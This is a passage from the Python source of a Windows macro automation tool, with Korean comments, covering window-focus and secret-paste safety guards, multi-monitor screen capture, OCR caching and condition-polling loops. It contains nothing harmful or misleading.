                window_utils.focus_window(bound)
                time.sleep(self.BOUND_FOCUS_SETTLE_SECONDS)
                seen, ok = look()
        except Exception as exc:          # 창 정보를 못 읽었다 - 입력을 막을 근거가 없다(기존 동작)
            self._warn_step("연결된 창 확인 실패", exc, once_key="bound_input_guard")
            return
        if ok:
            self._note_last_input_window(point, seen)
            return
        bound_title = window_utils.window_title(bound) or "연결된 창"
        seen_title = window_utils.window_title(seen) or "알 수 없는 창"
        if point is None:
            why = (f"키 입력이 연결된 창 '{bound_title}'이 아니라 맨 앞 창 '{seen_title}'(으)로 가게 되어 정지했습니다 "
                   "(연결된 창을 맨 앞에 표시하지 못했습니다)")
        else:
            why = (f"클릭할 위치 ({int(point[0])}, {int(point[1])})를 연결된 창 '{bound_title}'이 아니라 "
                   f"'{seen_title}'이(가) 가리고 있어 정지했습니다")
        if self.update_status:
            self.update_status(f"⚠️ {why}. 다른 창에 입력하지 않으려고 정지합니다.")
        self._record_failure("bound_window_not_target", why,
                             detail={"연결된 창": bound_title, "입력이 갈 창": seen_title},
                             outcome="매크로 정지")
        self.is_running = False
        raise MacroTriggerException()

    def _note_last_input_window(self, point=None, seen=None):
        """🔐 이번 실행에서 마지막으로 클릭·키를 받은 창을 적어 둔다 - 비밀값 붙여넣기 직전에 맨 앞 창과 맞대 본다
        (_guard_secret_paste). 바탕화면·작업 표시줄을 누른 것은 적지 않고 지운다(바로가기로 다른 프로그램을 켠 것이다).
        창 정보를 못 읽으면 지운다 - 모르는 것을 '같은 창이다'의 근거로 남기지 않는다."""
        try:
            if seen is None:
                seen = (window_utils.foreground_window() if point is None
                        else window_utils.window_from_point(int(point[0]), int(point[1])))
            name = window_utils.window_process_name(seen).lower() if seen else ""
            self._last_input_window = None if not seen or name in SHELL_PROCESSES else (int(seen), name)
        except Exception:
            self._last_input_window = None

    def _guard_secret_paste(self):
        """🔐 비밀값을 붙여넣기 직전, 맨 앞 창이 **이번 실행에서 입력을 받아 온 그 프로그램**인지 본다. 아니면 멈춘다.

        창에 묶은 사이클은 _guard_bound_input이 묶은 창과 맞대 보지만, 묶지 않은 사이클은 맨 앞 창을 보지 않았다 - 그 순간
        메신저 대화창이 앞에 나와 있으면 비밀번호가 그대로 그 창에 붙여넣어졌다. 그래서 비밀값이면:
          - 묶은 사이클은 묶은 창과, 묶지 않은 사이클은 바로 앞에서 클릭·키를 받은 창(_last_input_window)과 같은 프로그램이어야
            한다. '창 다루기 → 앞으로'는 그 창을 적고, '프로그램 실행'은 적어 둔 것을 지운다(새로 켠 프로그램이 받는다).
          - 맨 앞 창을 읽지 못하면 **붙여넣지 않는다**(묶은 창 확인은 이때 그냥 넘어간다 - 비밀값은 안전한 쪽으로 닫는다).
          - 앞에서 입력을 받은 창이 없으면(그 실행의 첫 입력이 비밀값) 맞댈 것이 없어 그대로 간다 - 도움말이 창 묶기를 권한다.
        클립보드에 올리기 **전에** 부른다."""
        if self.dry_run:
            return
        before = getattr(self, "_last_input_window", None)   # _guard_bound_input이 지금 창으로 덮어쓰기 전에 잡는다
        self._guard_bound_input()
        bound = getattr(self, "_current_bound_hwnd", None)
        detail = {}
        try:
            seen = window_utils.foreground_window()
            if not seen:
                raise OSError("맨 앞 창이 없습니다")
            if bound:
                ok = window_utils.same_program_window(seen, bound)
                target_title = window_utils.window_title(bound) or "연결된 창"
            elif before:
                hwnd, name = before
                ok = window_utils.same_program_window(seen, hwnd) or bool(
                    name and window_utils.window_process_name(seen).lower() == name)
                target_title = window_utils.window_title(hwnd) or name or "앞 액션의 창"
            else:
                return
            if ok:
                return
            seen_title = window_utils.window_title(seen) or window_utils.window_process_name(seen) or "알 수 없는 창"
            why = f"보안 키가 '{target_title}'이 아니라 맨 앞 창 '{seen_title}'(으)로 가게 되어 붙여넣지 않고 정지했습니다"
            detail = {"추가하려던 창": target_title, "맨 앞 창": seen_title}
        except Exception as exc:
            why = f"보안 키를 붙여넣기 전에 맨 앞 창을 확인하지 못해 정지했습니다({type(exc).__name__})"
        if self.update_status:
            self.update_status(f"🔐 {why}. 사이클을 대상 창에 연결하면 RUNNIVE가 창을 맨 앞에 표시한 뒤 입력합니다.")
        self._record_failure("secret_target_not_front", why, detail=detail or None, outcome="매크로 정지")
        self.is_running = False
        raise MacroTriggerException()

    def _stop_if_own_window_covers(self, point):
        """누를 자리나 키가 갈 곳이 Ornel 본 창이면 멈춘다(테스터 점검 C1).

        사람 판단에 답하려고 본 창을 띄운 뒤 그대로 두면 다음 클릭([환불 처리] 등)이 Ornel 창의 그 자리에
        떨어지고, 매크로는 '끝까지 돎'으로 끝났다 - 조용히 다른 결과다. 창에 묶지 않은 사이클도 여기서 본다.
        확인할 수 없으면(콜백 없음·오류) 막지 않는다(예전 동작)."""
        check = getattr(self, "own_window_cover_callback", None)
        if not check:
            return
        try:
            hit = bool(check(int(point[0]), int(point[1])) if point is not None else check())
        except Exception:
            return
        if not hit:
            return
        if point is None:
            why = "키 입력이 RUNNIVE 창으로 가게 되어 정지했습니다"
        else:
            why = f"클릭할 위치 ({int(point[0])}, {int(point[1])})를 RUNNIVE 창이 가리고 있어 정지했습니다"
        if self.update_status:
            self.update_status(f"⚠️ {why}. RUNNIVE 창을 내리거나 이동한 뒤 다시 실행하세요.")
        self._record_failure("own_window_covers_target", why, outcome="매크로 정지")
        self.is_running = False
        raise MacroTriggerException()

    def _warn_if_input_blocked(self, action, coords, bg):
        """입력이 들어갈 창이 **관리자 권한이라 Windows가 막으면** 알린다. 멈추지는 않는다.

        Windows는 낮은 권한 프로그램이 관리자 권한 프로그램에 클릭·키를 보내는 것을 조용히 막는다.
        매크로는 성공한 것처럼 흘러가는데 대상에는 아무 일도 안 일어나서, 사용자는 좌표를 다시 찍는
        헛수고를 한다. 스토어판 Ornel은 관리자 권한으로 켤 수도 없어서 이유를 알려주는 게 전부다.

        같은 창을 짧은 간격으로 반복해 묻지 않는다(액션은 1초에 수십 번도 돈다). 알림은 프로그램마다
        실행당 한 번이다(_log_and_notify의 once_key)."""
        atype = action.get("type")
        try:
            if bg is not None:
                hwnd = bg[0]
            elif atype in self._COORD_ACTION_TYPES:
                if not coords:
                    return
                x, y = coords[0]
                hwnd = window_utils.window_from_point(int(x), int(y))
            elif atype in self._KEYBOARD_ACTION_TYPES:
                hwnd = window_utils.foreground_window()
            else:
                return
            if not hwnd:
                return
            cache = getattr(self, "_input_block_cache", None)
            if cache is None:
                cache = self._input_block_cache = {}
            now = time.monotonic()
            hit = cache.get(hwnd)
            if hit and now - hit[0] < self._INPUT_BLOCK_CHECK_TTL:
                blocked = hit[1]
            else:
                blocked = window_utils.input_blocked_by_privilege(hwnd)
                cache[hwnd] = (now, blocked)
            if not blocked:
                return
            program = window_utils.window_process_name(hwnd) or "대상 프로그램"
        except Exception:
            return    # 알아내다 실패했다고 매크로를 멈추거나 헛경고를 띄우지 않는다
        try:
            from app_identity import package_full_name
            store = bool(package_full_name())
        except Exception:
            store = False
        way_out = ("그 프로그램을 관리자 권한 없이 실행하세요(스토어판 RUNNIVE는 관리자 권한으로 실행할 수 없습니다)"
                   if store else
                   "그 프로그램을 관리자 권한 없이 실행하거나, RUNNIVE도 관리자 권한으로 실행하세요")
        name = action.get("name") or atype or "액션"
        self._warn_step(
            f"'{name}'의 입력이 차단됩니다",
            f"'{program}'이(가) 관리자 권한으로 실행 중이라 Windows가 RUNNIVE의 클릭·키 입력을 차단합니다. "
            f"매크로는 계속 실행되지만 그 프로그램에는 아무 일도 일어나지 않습니다 — {way_out}",
            once_key=f"input_blocked:{program.lower()}")

    def _warn_if_coords_offscreen(self, action, coords):
        """찍을 자리가 지금 화면 밖이면 알린다. **멈추지는 않는다.**

        화면 밖을 누르라고 하면 Windows가 조용히 가장자리로 끌어당긴다. 실측:
        (5000, 3000) 요청 -> 커서는 (1919, 1079). 그러면 매크로는 "정상 실행"으로
        보이면서 화면 구석에 있는 엉뚱한 것을 누른다.

        언제 생기나: 큰 모니터에서 만든 매크로를 노트북에서 돌릴 때, 보조 모니터를
        뺐을 때, 화면 배치를 바꿨을 때. 전부 사용자 잘못이 아니고, 단서도 하나도 없다.
        검색 범위가 화면 밖일 때 이미 알려주고 있는데(_find_targets) 정작 더 흔한
        '클릭 좌표'는 아무 말이 없었다.

        멈추지 않는 이유도 그 경고와 같다 - 알리기만 하고 매크로는 계속 간다."""
        rect = self._virtual_screen_rect()
        if not rect or not coords:
            return
        left, top, right, bottom = rect
        # 녹화한 마우스 이동은 화면 끝을 스치면 몇 픽셀 밖으로 적힌다. 누르는 것이 아니고 키의 좌표도 쓰지 않는다.
        kinds = action.get("buttons") if action.get("type") in ("record", "multi") else None
        kinds = kinds if isinstance(kinds, list) else []
        outside = [(int(x), int(y)) for i, (x, y) in enumerate(coords)
                   if not (left <= int(x) < right and top <= int(y) < bottom)
                   and not (i < len(kinds) and kinds[i] in ("move", "key_tap", "key_down", "key_up"))]
        if not outside:
            return
        name = action.get("name") or action.get("type") or "액션"
        shown = ", ".join(f"({x}, {y})" for x, y in outside[:3])
        more = f" 외 {len(outside) - 3}곳" if len(outside) > 3 else ""
        # _log_and_notify가 "{context}: {exc}"로 붙이므로, 설명은 context에 두고
        # 문제의 좌표는 exc에 둔다 - 양쪽에 다 넣으면 같은 숫자가 두 번 나온다.
        self._warn_step(
            f"'{name}'의 좌표가 현재 화면 밖입니다 "
            f"(화면 {left},{top}~{right},{bottom}) — Windows가 가장자리로 끌어당기므로 "
            f"잘못된 위치를 누릅니다. 모니터 배치가 변경됐다면 좌표를 다시 지정해 주세요",
            ValueError(f"{shown}{more}"),
            once_key=f"coords_oob:{action.get('id') or name}")

    @recording_media.outside_capture
    def _grab_screen(self):
        """화면 캡처. **모든 모니터**를 담은 이미지와 그 이미지의 원점(화면 좌표)을 돌려준다.

        반환: (PIL.Image, origin_x, origin_y)

        예전에는 `pyautogui.screenshot()`을 썼는데 그건 **주 모니터만** 찍는다. 모니터가
        2개가 되는 순간 보조 모니터의 내용은 이미지·텍스트 조건과 화면 인식 클릭에서 영영 안
        보였다. 클릭 자체는 가상 화면 좌표로 되므로 "클릭은 되는데 조건만 안 걸리는"
        혼란스러운 상태가 됐다.

        `ImageGrab.grab(all_screens=True)`는 가상 화면 전체를 찍고, 그 이미지의 (0,0)은
        화면 좌표 (0,0)이 아니라 **가상 화면 원점**이다. 그래서 원점을 함께 돌려준다 -
        영역(search_regions)과 매칭 결과 좌표를 이 값으로 오가며 변환해야 한다.
        변환을 호출부에 흩뿌리지 않으려고 _region_to_image / _image_point_to_screen을 뒀다.

        모니터가 1개면 원점이 (0,0)이라 모든 변환이 항등이 되어 기존 동작과 완전히 같다."""
        self._emit_metric("screen_captures")
        self._wait_for_usable_screen()
        ox, oy = self._virtual_screen_origin()
        try:
            from PIL import ImageGrab
            img = ImageGrab.grab(all_screens=True)
            if self._capture_is_blank(img):
                img = self._wait_for_readable_screen(img, lambda: ImageGrab.grab(all_screens=True))
                ox, oy = self._virtual_screen_origin()
            return img, ox, oy
        except Exception as e:
            # all_screens는 Windows 전용이다. 실패하면 예전 방식으로 떨어진다 - 보조
            # 모니터는 못 보지만 주 모니터는 지금까지와 똑같이 동작한다.
            self._warn_step("전체 모니터 캡처 실패(주 모니터만 사용)", e, once_key="grab_all")
            return pyautogui.screenshot(), 0, 0

    # 모든 모니터가 통째로 새까맣게 찍히면 다시 찍어 보는 간격(초). 화면 보안 제품은 캡처 시도마다 기록을 남기므로 촘촘히 찍지 않는다.
    BLANK_SCREEN_POLL_SECONDS = 5.0

    @staticmethod
    def _capture_is_blank(img):
        """모든 모니터를 찍은 그림이 통째로 검은가(화면 보안이 캡처를 막음·원격 데스크톱 창 최소화 등). 확인 못 하면 False."""
        try:
            extrema = img.getextrema()
        except Exception:
            return False
        if extrema and not isinstance(extrema[0], tuple):
            extrema = (extrema,)
        return all(high <= 2 for _low, high in extrema[:3])

    def _wait_for_readable_screen(self, img, grab):
        """🖤 화면이 통째로 검게 찍힌다 - 그대로 판정하면 그림·글자는 '못 찾음', '사라지면'은 곧바로 참이 된다(4차 점검 C1).
        실행 중이면 **판정하지 않고 기다리다가** 화면이 보이면 그 그림으로 이어 간다. 기다리는 동안 전체 실행 시간 제한은 흐른다.
        리허설·실행 밖(찾아보기 등)에서는 기다리지 않는다 - 검은 그림을 그대로 돌려준다."""
        if self.dry_run or not self.is_running:
            return img
        speaker = threading.current_thread() is getattr(self, "macro_thread", None)
        started = time.monotonic()
        if speaker:
            message = ("🖤 화면을 읽을 수 없어(모든 모니터가 검게 캡처됨) 판정하지 않고 대기합니다. 화면 보안 프로그램이 캡처를 차단하거나, "
                       "원격 데스크톱 창이 최소화됐을 때 그렇습니다. 화면이 보이면 계속합니다.")
            self._note_run_issue("warn", "screen_unreadable", message)
            if self.update_status:
                self.update_status(message)
            if self.notify_alert_callback:
                try:
                    self.notify_alert_callback(f"🖤 '{self.macro_name or '매크로'}' — {message}", False)
                except TypeError:
                    self.notify_alert_callback(message)
                except Exception:
                    pass
        while self.is_running:
            self._wait_while_paused()
            self._check_global_duration()
            deadline = time.monotonic() + self.BLANK_SCREEN_POLL_SECONDS
            while self.is_running and time.monotonic() < deadline:
                time.sleep(0.05)
            if not self.is_running:
                break
            try:
                fresh = grab()
            except Exception:
                continue
            if not self._capture_is_blank(fresh):
                img = fresh
                if speaker and self.update_status:
                    self.update_status(f"🖥 화면이 다시 보여 계속합니다({int(time.monotonic() - started)}초 대기했습니다).")
                break
        return img

    def _search_window_regions(self, cond, raw_regions):
        """🪟 '이 창 안에서만 찾기' → 지금 그 창의 사각형(화면 좌표) 목록. 창이 옮겨져도 따라간다.
        검색 영역도 정했으면 그 영역 중 창 안쪽만. 맞는 창이 여럿이면 모두 본다(하나를 말없이 고르지 않는다).
        창이 없거나 최소화됐으면 빈 목록 - 부르는 쪽이 '못 찾음'으로 둔다(다른 창의 같은 글자에 걸리면 안 된다)."""
        import window_utils as _wu
        wb = search_window_of(cond) or {}
        name = cond.get("name") or ""
        title = str(wb.get("title_pattern") or "").strip()
        boxes = []
        for win in windows_matching_binding(wb):
            box = _wu.window_rect(win.get("hwnd"))
            if box and box[0] > -20000:           # 최소화된 창은 (-32000, -32000)에 숨는다
                boxes.append(box)
        if not boxes:
            self._warn_step(
                f"조건 '{name}': 찾을 창 '{title}'이(가) 없거나 최소화된 동안에는 찾지 못한 것으로 봤습니다",
                ValueError(title), once_key=f"search_window_missing:{name}")
            return []
        if not raw_regions:
            return [list(box) for box in boxes]
        clipped = []
        for region in raw_regions:
            try:
                rx1, ry1, rx2, ry2 = (int(v) for v in region[:4])
            except (TypeError, ValueError):
                continue
            for bx1, by1, bx2, by2 in boxes:
                x1, y1, x2, y2 = max(rx1, bx1), max(ry1, by1), min(rx2, bx2), min(ry2, by2)
                if x2 > x1 and y2 > y1:
                    clipped.append([x1, y1, x2, y2])
        if not clipped:
            self._warn_step(
                f"조건 '{name}': 검색 영역이 찾을 창 '{title}' 밖에 있어 찾지 못한 것으로 봤습니다(창이 이동했을 수 있습니다)",
                ValueError(str(raw_regions)), once_key=f"search_window_outside:{name}")
        return clipped

    @staticmethod
    def _region_to_image(r, img, origin):
        """화면 좌표 사각형 [x1,y1,x2,y2] -> 이미지 픽셀 좌표로 변환하고 이미지 밖을 잘라낸다.
        완전히 이미지 밖이면 None."""
        ox, oy = origin
        x1, y1, x2, y2 = int(r[0]) - ox, int(r[1]) - oy, int(r[2]) - ox, int(r[3]) - oy
        x1, y1 = max(0, x1), max(0, y1)
        x2, y2 = min(img.width, x2), min(img.height, y2)
        if x2 <= x1 or y2 <= y1:
            return None
        return x1, y1, x2, y2

    @staticmethod
    def _image_point_to_screen(px, py, origin):
        """이미지 픽셀 좌표 -> 클릭에 쓸 화면 좌표."""
        return px + origin[0], py + origin[1]

    def _ocr_full_screen(self, screenshot_pil):
        """전체 화면 OCR. 직전 폴링과 화면이 픽셀 단위로 같으면 결과를 재사용한다.

        이 PC에서 실측한 값(1920x1080, WinRT OCR):

            전체 화면 OCR        약 1,587 ms   (최초 1회는 엔진 초기화까지 2,740 ms)
            전체 픽셀 해시        약 57 ms      (OCR의 3.6%)

        **즉 기본 폴링 간격 0.5초는 원래 지킬 수 없는 값이었다** - 한 번 읽는 데 1.6초가
        걸리므로 검색 범위 없는 텍스트 조건은 사실상 쉬지 않고 OCR을 돌린다. 화면이 안
        바뀌었으면 결과도 반드시 같으므로, 그 경우를 건너뛰는 것만으로 1,587ms가 57ms가 된다.

        **비교는 반드시 정확해야 한다.** 썸네일이나 샘플링으로 줄이면 훨씬 싸지지만(실측 25ms)
        구석의 작은 글씨 한 자가 바뀐 것을 놓친다 - 실제로 8칸 간격 샘플링은 놓쳤다. 감지
        실패("떠 있는데 안 걸린다")는 이 기능에서 가장 나쁜 결과라, 32ms 아끼자고 감수할
        위험이 아니다. 전체 해시는 바뀌면 반드시 다시 읽으므로 틀릴 수가 없다.

        화면이 매번 조금씩 변하는 환경(애니메이션 배경 등)에서는 57ms만 손해인데, 어차피
        그 뒤에 1,587ms짜리 OCR이 이어지므로 무시할 수준이다."""
        import hashlib as _hashlib
        try:
            sig = _hashlib.blake2b(screenshot_pil.tobytes(), digest_size=16).digest()
        except Exception:
            # 지문을 못 만들면 캐시를 포기하고 그냥 OCR한다 - 느려질 뿐 틀리지는 않는다.
            self._emit_metric("ocr_calls")
            return perform_ocr(screenshot_pil).lower().replace(" ", "")

        cached = getattr(self, "_ocr_cache", None)
        if cached is not None and cached[0] == sig:
            self._ocr_cache_hits = getattr(self, "_ocr_cache_hits", 0) + 1
            self._emit_metric("ocr_cache_hits")
            return cached[1]

        self._emit_metric("ocr_calls")
        self._emit_metric("ocr_cache_misses")
        spaced = perform_ocr(screenshot_pil).lower()
        text = spaced.replace(" ", "")
        self._ocr_cache = (sig, text)
        # '낱말 시작' 일치(text_appears)는 띄어쓰기가 있는 원문이 필요하다 - 같은 화면이면 다시 읽지 않는다.
        self._ocr_spaced_cache = (sig, spaced)
        self._ocr_cache_misses = getattr(self, "_ocr_cache_misses", 0) + 1
        return text

    def _ocr_full_screen_spaced(self, screenshot_pil):
        """전체 화면 OCR의 띄어쓰기 있는 원문(낱말 시작 일치용). 같은 화면이면 _ocr_full_screen이 남긴 것을 쓴다."""
        import hashlib as _hashlib
        try:
            sig = _hashlib.blake2b(screenshot_pil.tobytes(), digest_size=16).digest()
        except Exception:
            sig = None
        cached = getattr(self, "_ocr_spaced_cache", None)
        if sig is not None and cached is not None and cached[0] == sig:
            return cached[1]
        self._ocr_full_screen(screenshot_pil)
        cached = getattr(self, "_ocr_spaced_cache", None)
        if sig is not None and cached is not None and cached[0] == sig:
            return cached[1]
        self._emit_metric("ocr_calls")
        return perform_ocr(screenshot_pil).lower()

    def _capture_for_conditions(self, needs_screenshot, needs_ocr_full):
        """조건 평가에 넘길 (스크린샷, 전체화면 OCR 텍스트)를 만든다.

        폴링 루프 세 곳(_condition_monitor_loop, _execute_sequence_trigger,
        _execute_trigger_block)이 똑같은 코드를 각자 갖고 있던 것을 모았다. 셋이 따로
        있으면 OCR 캐시 같은 개선을 한 곳에만 적용하고 나머지를 빠뜨리기 쉽다.

        반환: (스크린샷 또는 None, 전체화면 OCR 텍스트, 이미지 원점(화면 좌표))

        원점을 인스턴스 속성에 숨기지 않고 같이 돌려주는 이유: 이 값과 이미지는 반드시
        짝으로 움직여야 하는데, 속성으로 두면 캡처 없이 평가하는 경로가 옛 원점을 들고
        있다가 조용히 어긋난다. 좌표 두 벌이 서로 다른 기준을 갖는 실수는 이 저장소에서
        이미 한 번 났었다(녹화 상대좌표의 coords/paths 건)."""
        screenshot_pil, ox, oy = None, 0, 0
        if needs_screenshot:
            screenshot_pil, ox, oy = self._grab_screen()
        screen_text_full = ""
        if needs_ocr_full and screenshot_pil:
            screen_text_full = self._ocr_full_screen(screenshot_pil)
        return screenshot_pil, screen_text_full, (ox, oy)

    def _cond_poll_interval(self, cond, default=0.5):
        """이 조건을 얼마나 자주 확인할지(초). 조건마다 지정할 수 있고, 없으면 기본 0.5초.

        전체 화면 OCR처럼 비싼 조건은 간격을 늘려 부담을 줄이고, 놓치면 안 되는 짧은 표시는
        줄일 수 있게 하기 위한 것이다. 0 이하나 이상한 값이 들어오면 기본값으로 되돌린다 -
        0으로 두면 폴링 루프가 CPU를 태운다."""
        raw = cond.get("poll_interval")
        if raw in (None, ""):
            return default
        try:
            secs = float(raw) * unit_to_seconds_multiplier(cond.get("poll_interval_unit", "s"))
        except (TypeError, ValueError, OverflowError):
            return default
        if not math.isfinite(secs) or secs <= 0:
            return default
        return min(secs, 3600.0)

    def _next_poll_delay(self, cond, default=None):
        """How long a trigger-check loop should sleep before its next condition evaluation.
        Non-time conditions keep the existing default cadence. Time conditions tighten this as
        the target approaches so the loop reliably lands inside _precise_spin_wait's ~30ms
        catchment window instead of overshooting past it."""
        if default is None:
            default = self._cond_poll_interval(cond)
        if cond.get("cond_type") != "time":
            return default
        if not self._server_time_ready(cond, wait=False):
            return 0.1
        now = self._get_effective_now(cond)
        target_dt = self._get_time_condition_target(cond, now)
        if target_dt is None:
            return default
        remaining = (target_dt - now).total_seconds()
        # **이미 지나간 시각은 촘촘히 볼 이유가 없다.** 감지 창(-1.0초)을 벗어났으면
        # 이번 차례는 끝난 것이고, daily는 내일을 기다리는 중이다.
        #
        # 예전에는 아래 `remaining <= 0.05` 하나로 묶여 있어서, 한참 지난 시각도 간격 0을
        # 받아 폴링 루프가 쉬지 않고 돌았다. 이상한 설정이 아니라 **"매일 09시" 트리거를
        # 10시에 시작한** 평범한 경우가 그렇다 - 자정까지 CPU 한 코어를 태운다.
        # 실측: 0.5초에 84,500번 확인(정상은 10번).
        if remaining < -1.0:
            if cond.get("time_mode") != "daily":
                return default
            # 매일이면 다음 회차까지 - 자정(00:00:00) 예약은 오늘 회차가 늘 지나 있어, 기본 주기만큼 늦게 실행됐다.
            remaining = (next_daily_run(now, target_dt.hour, target_dt.minute, target_dt.second,
                                        time_condition_weekdays(cond)) - now).total_seconds()
        if remaining <= 0.05:
            return 0.0
        if remaining < 2.0:
            return 0.01
        if remaining < 10.0:
            return 0.1
        if remaining < 60.0:
            return 0.3
        return min(default, remaining)

    def _interruptible_poll_sleep(self, delay):
        """Sleeps up to `delay` seconds in small chunks, rechecking self.is_running between each -
        used by the trigger-condition poll loops (_execute_sequence_trigger/_execute_trigger_block)
        so pressing Stop is noticed within ~20ms instead of up to the full poll delay. Previously a
        single flat time.sleep(delay) - since `delay` defaults to 0.5s for image/text/variable
        conditions, Stop could take up to ~0.5s to actually take effect. When `delay` is already
        smaller than the chunk size (as it is near a scheduled time-condition target, see
        _next_poll_delay), this degrades to the exact same single sleep as before."""
        chunk = 0.02
        remaining = delay
        # 🖐 조건을 오래 기다리는 동안에도 '마우스를 잡으면 멈추기'를 본다(4차 점검 B6). 예전엔 액션 사이 대기에서만 봐서,
        # 20분째 '다운로드 완료'를 기다리다 사람이 돌아와 일하면 글자가 뜨는 순간 마우스를 빼앗았다.
        # 기준점은 이번 폴링 간격의 처음 자리 - 그 사이 화면 확인은 커서를 옮기지 않는다.
        anchor = self._takeover_anchor()
        while remaining > 0 and self.is_running:
            # 조건이 나타나기를 기다리는 동안(트리거 폴링)에도 일시중지가 먹히도록.
            # 멈춰 있던 시간은 remaining에서 차감하지 않으므로 남은 폴링 간격이 보존된다.
            if not self._pause_gate.is_set():
                self._wait_while_paused()
                if anchor is not None:
                    anchor = self._takeover_anchor()     # 멈춘 동안 사람이 쓴 것은 잡은 게 아니다
            # 🔁 백그라운드 감시도 이 대기 중에 처리한다. 예전엔 액션 사이 대기에서만 처리해서, '완료 표시 기다리기'
            # 도중 '오류 팝업 닫기' 감시가 걸려도 아무도 닫지 않아 팝업이 완료 표시를 가린 채 밤새 멈췄다.
            if self._check_and_handle_trigger() and anchor is not None:
                anchor = self._takeover_anchor()         # 감시가 커서를 옮겼다 - 사람이 아니다
            if self._user_took_over(anchor):
                if self._stop_for_user_takeover():
                    break
                anchor = self._takeover_anchor()         # 일시정지했다 - 이어 하면 그 자리부터 다시 본다
                continue
            this_chunk = min(chunk, remaining)
            time.sleep(this_chunk)
            remaining -= this_chunk

    @contextmanager
    def _timer_resolution_boost(self):
        """Raises the Windows system timer resolution to 1ms (from the ~15.6ms default) for the
        duration of a blocking trigger-wait loop, so the time.sleep() calls _next_poll_delay hands
        back during the final approach to a scheduled moment are themselves more accurate - this
        reduces the chance a single sleep overshoots past _precise_spin_wait's ~30ms catchment
        window. Scoped to just this wait (not the whole app) via timeBeginPeriod/timeEndPeriod."""
        raised = False
        try:
            ctypes.windll.winmm.timeBeginPeriod(1)
            raised = True
        except Exception:
            pass
        try:
            yield
        finally:
            if raised:
                try:
                    ctypes.windll.winmm.timeEndPeriod(1)
                except Exception:
                    pass

    @contextmanager
    def _timer_resolution_for_wait(self):
        """조건 대기용: 1ms 타이머를 **시간 조건의 마지막 몇 초에만** 건다(4차 점검 A6). 예전엔 글자·그림 조건을
        몇 시간 기다리는 동안에도 내내 걸려 노트북이 깊은 절전 상태로 못 들어갔다. 루프가 `want()`로 알린다."""
        boost = _TimerBoost()
        try:
            yield boost
        finally:
            boost.want(False)

    def _wait_poll_sleep(self, cond, boost, until=None):
        delay = self._poll_delay_within(self._next_poll_delay(cond), until)
        boost.want(cond.get("cond_type") == "time" and delay <= _TimerBoost.FINE_DELAY)
        self._interruptible_poll_sleep(delay)

    def _poll_delay_within(self, delay, until=None):
        """확인 주기를 최대 대기(until, _now 기준)와 전체 실행 시간 안으로 줄인다. 예전엔 주기만큼 다 기다려,
        최대 대기 1초·주기 6초면 6초를 기다렸다."""
        limits = [self._global_duration_left()]
        if until is not None:
            limits.append(until - self._now())
        return max(0.0, min([delay] + [left for left in limits if left is not None]))

    def _condition_monitor_loop(self, stop_event=None):
        stop_event = stop_event or self._condition_stop_event
        # 감시마다 다음 확인 시각(time.monotonic). **조건의 확인 주기(poll_interval)를 감시마다 따로
        # 지킨다** - 예전엔 모든 감시를 한 바퀴 0.5초마다 한꺼번에 봐서, 주기를 5초로 둔 무거운 글자
        # 조건도 0.5초마다 화면 전체를 읽었다. 반대로 느린 감시 때문에 빠른 감시가 늦어지지도 않는다.
        # 같은 때 차례가 된 화면 조건들은 지금처럼 스크린샷 한 장을 나눠 쓴다. 실행 동안만 쓰는 값이라
        # 저장하지 않는다(재시작해도 이 스레드는 그대로라 함께 유지된다).
        next_due = {}
        # 감시가 마지막으로 작업을 부른 시각. 차례가 된 감시는 오래전에 부른 것부터 본다 - 목록 순서로만 보면, 위 감시의 상태가
        # 계속 맞고 처리가 확인 주기보다 길 때 늘 위 감시만 걸려 아래 감시(매크로 정지 포함)는 한 번도 확인되지 않는다.
        last_fired = {}
        while self.is_running and not stop_event.is_set():
            # 일시중지 중에는 감시도 멈춘다. 이 게이트가 없으면 Pause를 눌러도 배경 감시가
            # 계속 전체 화면 스크린샷과 OCR을 돌린다 - 실행이 멈춘 동안 낼 이유가 없는 비용이다.
            self._wait_while_paused()
            if not self.is_running or stop_event.is_set():
                break

            monitors = self._background_monitors_for_runtime()
            if not monitors:
                stop_event.wait(1.0)
                continue

            valid_ids = []
            due_monitors = []
            # 감시가 부른 작업을 처리하는 동안은 '조건이 맞는 동안' 감시를 확인하지 않는다. 팝업을 닫는 사이클이 팝업을 아직
            # 닫기 전에 같은 팝업을 또 감지해, 닫은 뒤에 한 번 더 실행됐다. 나타날 때·사라질 때·시간·신호는 순간의 일이라
            # 지금처럼 확인해 줄을 세운다.
            handling = self._is_handling_trigger
            held_back = False
            try:
                needs_screenshot = False
                needs_ocr_full = False

                # 차례가 된 감시만 고른다(아직 작업을 부른 적이 없는 감시끼리는 목록 순서 그대로 - 앞 항목이 먼저).
                now = time.monotonic()
                for idx, monitor in enumerate(monitors):
                    c_idx = self._reference_index(
                        monitor.get("cond_index"), len(self.conditions))
                    if c_idx is None:
                        continue
                    monitor_id = monitor.get("id", str(idx))
                    cond = self.conditions[c_idx]
                    if (handling and cond.get("cond_type") not in ("time", "signal")
                            and (monitor.get("trigger_mode") or cond.get("trigger_mode", "always")) == "always"):
                        held_back = True
                        continue
                    valid_ids.append(monitor_id)
                    if next_due.get(monitor_id, 0.0) > now:
                        continue
                    due_monitors.append((monitor_id, monitor, cond))
                    c_type = cond.get("cond_type", "image")
                    if c_type in ["image", "text"]:
                        needs_screenshot = True
                    if condition_needs_full_ocr(cond):
                        needs_ocr_full = True
                due_monitors.sort(key=lambda due: last_fired.get(due[0], 0.0))

                if due_monitors:
                    screenshot_pil, screen_text_full, screen_origin = self._capture_for_conditions(
                        needs_screenshot, needs_ocr_full)

                for monitor_id, monitor, cond in due_monitors:
                    if not self.is_running or stop_event.is_set(): break

                    try:
                        is_detected = self._evaluate_single_condition(
                            cond, screenshot_pil, screen_text_full, screen_origin, monitor_id)
                        next_delay = self._next_poll_delay(cond)
                    except Exception as e:
                        # 이 감시만 건너뛴다 - 예전엔 하나가 실패하면 목록에서 그 아래 감시가 한 번도 확인되지 않았다.
                        self._warn_step(f"배경 조건 감시 실패 (조건 '{cond.get('name') or ''}')", e,
                                        once_key=f"cond_scan:{monitor_id}")
                        next_due[monitor_id] = time.monotonic() + 0.5
                        continue
                    # 확인하는 사이(전체 화면 글자 읽기는 1초 가까이 걸린다) 정지됐을 수 있다. 그러면
                    # 이 결과는 버린다 - 곧바로 다음 실행이 시작됐다면, 여기서 쓰는 condition_states가
                    # 새 실행의 "나타날 때/사라질 때" 판단을 이전 실행의 값으로 어긋나게 만든다.
                    if not self.is_running or stop_event.is_set():
                        break
                    # 다음 차례: 확인을 마친 때부터 이 조건의 주기만큼(사이클 안·대기 트리거의 "확인하고
